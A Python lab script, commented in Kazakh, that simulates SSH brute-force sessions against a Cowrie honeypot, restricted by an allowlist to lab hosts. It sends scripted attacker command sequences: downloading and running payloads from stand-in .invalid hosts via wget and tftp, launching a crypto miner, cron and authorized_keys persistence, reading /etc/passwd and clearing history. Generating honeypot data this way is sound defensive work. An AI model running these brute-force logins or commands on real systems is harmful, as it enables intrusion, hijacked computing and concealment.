"""
Лабораториялық шабуыл симуляторы: ТЕК лаб желісіндегі Cowrie-ге.
Қауіпсіздік: хост allowlist-пен шектелген; сыртқы мекенжайларға қосылмайды.
Cowrie — фейк shell: командалар шын орындалмайды. URL-дар .invalid доменінде (жүктелмейді).
Қолдану (контейнер ішінде):  python attack.py --sessions 150
"""
import argparse
import random
import time

import paramiko

ALLOWED = {"cowrie", "localhost", "127.0.0.1"}
USERS = ["root", "admin", "ubuntu", "pi", "oracle"]
PWDS = ["123456", "admin", "password", "root", "raspberry", "ubnt", "qwerty", "toor"]
RECON = ["uname -a", "cat /proc/cpuinfo", "free -m", "lscpu", "whoami", "id", "w", "ps aux",
         "ls -la", "ifconfig", "netstat -an", "df -h", "cat /etc/passwd", "uptime"]
SCEN = {
    "bruteforce": [],
    "checker": ['echo -e "\\x6F\\x6B"', "uname -a"],
    "recon": None,
    "miner": ["cd /tmp", "wget http://lab.invalid/x.sh -O .x.sh", "chmod +x .x.sh", "./.x.sh",
              "nohup ./xmrig -o stratum+tcp://pool.invalid:3333 -u abcdef0123456789abcdef0123456789 &",
              '(crontab -l; echo "*/10 * * * * /tmp/.x.sh") | crontab -', "pkill -f minerd", "rm -rf /tmp/.x.sh", "history -c"],
    "iot_bot": ["enable", "system", "shell", "sh", "/bin/busybox ECCHI", "cat /proc/mounts; /bin/busybox ECCHI",
                "tftp -g -r bot.arm lab.invalid", "chmod 777 bot.mips"],
    "persistence": ["cd ~; rm -rf .ssh; mkdir .ssh",
                    'echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC' + "x" * 120 + '== bot" >> .ssh/authorized_keys',
                    "chmod -R go= ~/.ssh", "uname -a"],
}


def one_session(host, port, scen):
    cli = paramiko.SSHClient()
    cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    fails = 0
    tries = random.randint(5, 12) if scen == "bruteforce" else random.randint(0, 2)
    for _ in range(tries):
        try:
            cli.connect(host, port=port, username=random.choice(USERS), password=random.choice(PWDS),
                        timeout=8, allow_agent=False, look_for_keys=False)
            break
        except paramiko.AuthenticationException:
            fails += 1
        except Exception as e:
            print("  қосылу қатесі:", e); return
    else:
        pass
    if not cli.get_transport() or not cli.get_transport().is_authenticated():
        try:
            cli.connect(host, port=port, username="root", password=random.choice(PWDS),
                        timeout=8, allow_agent=False, look_for_keys=False)
        except Exception:
            return
    cmds = random.sample(RECON, random.randint(4, 9)) if scen == "recon" else SCEN[scen]
    if cmds:
        ch = cli.invoke_shell(); time.sleep(0.4)
        for c in cmds:
            ch.send(c + "\n"); time.sleep(random.uniform(0.2, 0.8))
            while ch.recv_ready():
                ch.recv(4096)
        ch.send("exit\n"); time.sleep(0.2)
    cli.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="cowrie")
    ap.add_argument("--port", type=int, default=2222)
    ap.add_argument("--sessions", type=int, default=100)
    ap.add_argument("--seed", type=int, default=42)
    a = ap.parse_args()
    if a.host not in ALLOWED:
        raise SystemExit(f"Тыйым: {a.host} лаб хосты емес. Тек {sorted(ALLOWED)}.")
    random.seed(a.seed)
    names, w = ["bruteforce", "recon", "miner", "iot_bot", "persistence", "checker"], [30, 20, 15, 15, 8, 12]
    for i in range(a.sessions):
        s = random.choices(names, w)[0]
        print(f"[{i + 1}/{a.sessions}] {s}")
        try:
            one_session(a.host, a.port, s)
        except Exception as e:
            print("  қате:", e)
        time.sleep(0.3)


if __name__ == "__main__":
    main()
